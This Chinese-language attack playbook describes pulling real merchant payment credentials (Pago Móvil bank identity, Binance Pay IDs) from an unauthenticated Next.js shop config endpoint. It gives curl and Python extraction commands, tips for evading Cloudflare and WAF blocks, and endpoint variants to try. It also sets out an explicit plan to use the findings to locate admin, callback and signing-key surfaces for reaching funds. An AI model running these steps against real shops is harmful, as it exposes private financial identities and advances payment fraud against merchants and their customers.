# Next.js 商城 GET /api/config/public 匿名泄露真实商户收款凭据

## 前置条件
- 目标为 Next.js 自研游戏充值/礼卡/商品商城（前端 SPA 调 `/api/config/*`、`/api/catalog/*`）。
- 能直连目标 HTTPS；本机有代理/fake-ip 时加 `--noproxy '*'` 直连，带普通浏览器 UA（curl 默认 UA 有时被前置 WAF 拦）。
- 无需登录、无 Cookie、无 Referer、无 Token。

## 请求 / 命令
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
TARGET=https://<目标域名>
curl -sS --noproxy '*' -A "$UA" "$TARGET/api/config/public" -o cfg.json -w '%{http_code} %{size_download}\n'

# 抽关键凭据
python3 - <<'PY'
import json
d=json.load(open('cfg.json'))
for m in d.get('data',{}).get('paymentMethods',[]):
 print(m.get('id'), '->', json.dumps(m.get('metadata',{}), ensure_ascii=False))
dd=d.get('data',{})
for k in ('supportPhone','supportEmail','socials'):
 print(k,'=',dd.get(k))
PY
```

## 阴性对照（证明是设计缺陷而非全站裸奔）
```bash
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'admin-cfg %{http_code}\n' "$TARGET/api/config/admin"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'catalog-admin %{http_code}\n' "$TARGET/api/catalog/admin"
# 期望 403 {"error":"Unauthorized"} —— admin 面受保护，只有 public 配置匿名开放
```

## 判据（成立）
- `/api/config/public` → 200 application/json，`data.paymentMethods[].metadata` 中出现非占位、非沙箱的真实收款身份：
 - `pago-movil`: `banco` / `cedula` / `nombre` / `telefono` / `selectedAccountId` + 收款 QR。
 - `binance-personal`: `binancePayId` / `binancePayEmail` + QR。
- 同时 `data` 顶层常带 `supportPhone`、社交账号（Facebook/Instagram/TikTok）等商户对公信息。
- 判为「真实」的依据：字段是具体实名 + 具体银行 + 具体账号尾号/ID，而非 `demo/test/xxxx` 占位；且对照 admin 端点 403，说明这是有意对外展示收款方式的配置面误把凭据主体下发。

## 资金链路用途与边界
- 用处：还原出款/入金「对手方与发起面」——拿到运营方真实收款账户、收款渠道种类（本地银行 Pago Móvil + 加密 Binance Pay），据此定位后续要打的接口（下单/回调/后台）。
- 边界（别写成打到资金面）：此端点只给「收款身份」，**不给签名私钥/API Key/后台会话**。要真正下发资金需另找签名密钥面（前端 JS bundle、`/api/config/admin`、源码、后台弱口令、支付网关商户后台等）。本任务中该发现仅止于凭证获取阶段，未打通到账链路。

## 失败时的常见原因
- 加 UA 后仍 403/挑战页：前置 Cloudflare，需带上 `Accept: application/json` 与 `Referer: $TARGET/`，或更换出口 IP。
- 返回 SPA 外壳或 fake-ip 劫持：`--noproxy '*'` 或 `--resolve` 钉真实源站 IP。
- 路径变体：可并测 `/api/config`、`/api/config/public`、`/api/public/config`、`/api/settings/public`；Next.js 常见扁平 `/api/*` 路由。
- 200 但 metadata 为占位/demo：说明是测试环境或已脱敏，判不了成立。
